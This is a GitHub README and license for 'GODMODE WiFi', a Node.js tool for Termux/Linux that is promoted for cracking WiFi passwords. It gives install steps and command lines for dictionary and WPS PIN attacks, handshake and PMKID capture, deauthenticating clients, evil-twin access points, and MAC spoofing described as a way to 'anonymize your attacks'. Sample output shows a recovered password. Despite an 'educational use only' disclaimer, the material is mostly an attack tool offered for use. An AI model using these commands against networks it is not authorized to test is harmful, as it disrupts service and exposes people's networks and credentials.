```markdown
# 😈 GODMODE WiFi - Advanced Security Assessment Tool v2.0

<div align="center">

![Version](https://img.shields.io/badge/Version-2.0-red?style=for-the-badge)
![Node](https://img.shields.io/badge/Node.js-14%2B-green?style=for-the-badge)
![Platform](https://img.shields.io/badge/Platform-Android%20%7C%20Termux%20%7C%20Linux-blue?style=for-the-badge)
![License](https://img.shields.io/badge/License-MIT-yellow?style=for-the-badge)
![Root](https://img.shields.io/badge/Root-Required-red?style=for-the-badge)

<p align="center">
  <img src="https://readme-typing-svg.herokuapp.com?font=Fira+Code&weight=600&size=28&duration=3000&pause=1000&color=FF0000&center=true&vCenter=true&width=600&lines=GODMODE+WiFi+Cracker+v2.0;WPA2+%7C+WPA3+%7C+WPS+%7C+PMKID;Handshake+%7C+Deauth+%7C+Evil+Twin;Advanced+Security+Assessment" alt="Typing SVG" />
</p>

</div>

---

## ⚠️ DISCLAIMER

**FOR EDUCATIONAL PURPOSES AND AUTHORIZED SECURITY TESTING ONLY!**

This tool must ONLY be used on:
- ✅ Networks you OWN
- ✅ Networks you have WRITTEN PERMISSION to test
- ✅ Your own devices for learning purposes

**UNAUTHORIZED ACCESS TO COMPUTER NETWORKS IS ILLEGAL** under laws including:
- Computer Fraud and Abuse Act (CFAA) - USA
- Computer Misuse Act - UK
- Information Technology Act - India
- Similar laws worldwide

The developer assumes **NO LIABILITY** for misuse. By using this tool, you agree to use it legally and ethically.

---

## 🚀 FEATURES

### 📡 Reconnaissance
- **WiFi Network Scanning** - Discover all nearby networks with signal strength
- **BSSID & Channel Detection** - Identify access points precisely
- **Security Protocol Detection** - WEP/WPA/WPA2/WPA3 identification
- **WPS Vulnerability Detection** - Find WPS-enabled routers
- **Hidden Network Discovery** - Reveal hidden SSIDs

### 🔐 Attack Modules

| Attack | Description | Speed |
|--------|-------------|-------|
| **Dictionary Attack** | WPA2/WPA3 password cracking | ⚡⚡⚡ |
| **WPS PIN Attack** | Brute force WPS PIN | ⚡⚡ |
| **Handshake Capture** | 4-way handshake capture | ⚡⚡ |
| **PMKID Attack** | Clientless PMKID capture | ⚡⚡⚡ |
| **Deauthentication** | Client disconnection attack | ⚡⚡⚡ |
| **Evil Twin** | Rogue access point creation | ⚡⚡ |
| **MAC Spoofing** | Anonymize your attacks | ⚡ |

### 🛠️ Utility Features
- **Smart Wordlist Generator** - Auto-generate targeted wordlists
- **Handshake Cracker** - Crack captured .cap files
- **JSON Report Generation** - Document all findings
- **Discord Webhook Alerts** - Real-time notifications
- **Multi-threaded Cracking** - 3x faster password testing
- **Progress Tracking** - Live speed and ETA display

---

## 📥 INSTALLATION

### One-Line Install (Termux)
```bash
pkg update && pkg upgrade -y && pkg install nodejs git tsu -y && git clone https://github.com/Gan466/god-wifi.git && cd god-wifi && chmod +x god.js
```

Manual Installation

```bash
# 1. Update packages
pkg update && pkg upgrade -y

# 2. Install dependencies
pkg install nodejs git tsu -y

# 3. Install optional tools (for advanced attacks)
pkg install aircrack-ng hashcat hcxtools -y

# 4. Clone repository
git clone https://github.com/Gan466/god-wifi.git
cd god-wifi

# 5. Make executable
chmod +x god.js

# 6. Install npm dependencies
npm install
```

---

🎯 USAGE

Basic Commands

```bash
# Enter root mode first
tsu

# Show help
./god.js --help

# Scan networks
./god.js --scan

# Crack WiFi password
./god.js --crack "WiFi-Name" wpa2

# WPS attack
./god.js --wps "TargetWiFi"

# Capture handshake
./god.js --handshake "TargetWiFi"

# PMKID attack (faster, no clients needed)
./god.js --pmkid "TargetWiFi"
```

Advanced Commands

```bash
# Deauth all clients
./god.js --deauth "TargetWiFi"

# Deauth specific client
./god.js --deauth "TargetWiFi" AA:BB:CC:DD:EE:FF

# Spoof MAC address
./god.js --spoof

# Spoof specific MAC
./god.js --spoof 00:11:22:33:44:55

# Generate smart wordlist
./god.js --generate-wordlist

# Crack captured handshake
./god.js --crack-handshake handshakes/capture.cap

# Generate report
./god.js --report
```

Prepare Wordlist

Create wordlist.txt or auto-generate:

```bash
# Auto-generate (recommended)
./god.js --generate-wordlist
```
For better results, download rockyou.txt:
---

📊 EXAMPLE OUTPUT

```
   ██████╗  ██████╗ ██████╗ ███╗   ███╗ ██████╗ ██████╗ ███████╗
  ██╔════╝ ██╔═══██╗██╔══██╗████╗ ████║██╔═══██╗██╔══██╗██╔════╝
  ██║  ███╗██║   ██║██║  ██║██╔████╔██║██║   ██║██║  ██║█████╗  
  ██║   ██║██║   ██║██║  ██║██║╚██╔╝██║██║   ██║██║  ██║██╔══╝  
  ╚██████╔╝╚██████╔╝██████╔╝██║ ╚═╝ ██║╚██████╔╝██████╔╝███████╗
   ╚═════╝  ╚═════╝ ╚═════╝ ╚═╝     ╚═╝ ╚═════╝ ╚═════╝ ╚══════╝

╔══════════════════════════════════════════════════════════════╗
║     😈 GODMODE WiFi - Advanced Security Assessment v2.0     ║
║     Cracking | WPS | Handshake | PMKID | Deauth | Evil Twin║
╚══════════════════════════════════════════════════════════════╝

[+] Starting crack attack on MyWiFi (wpa2)
[+] Loaded 10000 passwords
[65.3%] Trying: password123 (6530/10000) [12.5 pwd/s] [522.4s]
[✓] PASSWORD FOUND! password123
[+] Connected to MyWiFi successfully!
[✓] Report saved to godmode_captures/cracked_MyWiFi.json
```

---

🛠️ REQUIREMENTS

Requirement Version Required
Node.js 14+ ✅ Yes
Root Access - ✅ Yes
Termux Latest ✅ Yes
Aircrack-ng 1.6+ ⚠️ Optional
Hashcat 6.0+ ⚠️ Optional
hcxtools 6.0+ ⚠️ Optional

---

📁 FILE STRUCTURE

```
god-wifi/
├── god.js                    # Main tool
├── wordlist.txt              # Password dictionary
├── package.json              # Node dependencies
├── README.md                 # Documentation
├── LICENSE                   # MIT License
├── godmode_captures/         # Output directory
│   ├── scan_*.json           # Scan results
│   ├── cracked_*.json        # Cracked passwords
│   └── pmkid_*.hash          # PMKID hashes
└── handshakes/               # Captured handshakes
    └── *.cap                 # Handshake files
```

---

🎓 LEARNING RESOURCES

· WiFi Security Guide
· Aircrack-ng Documentation
· Hashcat Wiki
· WPA3 Security Explained

---

🤝 CONTRIBUTING

Pull requests are welcome! For major changes, open an issue first.

Areas needing improvement:

· GUI interface
· More attack modules
· Cloud wordlist support
· Multi-target scanning
· Android app version

---

👨‍💻 CREDITS

· Original Creator: ZeltNamizake
· Enhanced Version: Gan466
· GitHub: Gan466/god-wifi

---

📜 LICENSE

MIT License - See LICENSE file

---

⭐ SUPPORT

If this tool helps you learn about WiFi security:

1. ⭐ Star this repository
2. 🍴 Fork and contribute
3. 📢 Share with others
4. 🐛 Report bugs

---

<div align="center">

Made with ❤️ for Security Education

https://img.shields.io/github/stars/Gan466/god-wifi?style=social
https://img.shields.io/github/forks/Gan466/god-wifi?style=social

</div>
```
---

LICENSE

```text
MIT License

Copyright (c) 2025 Gan466

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
SOFTWARE.
```

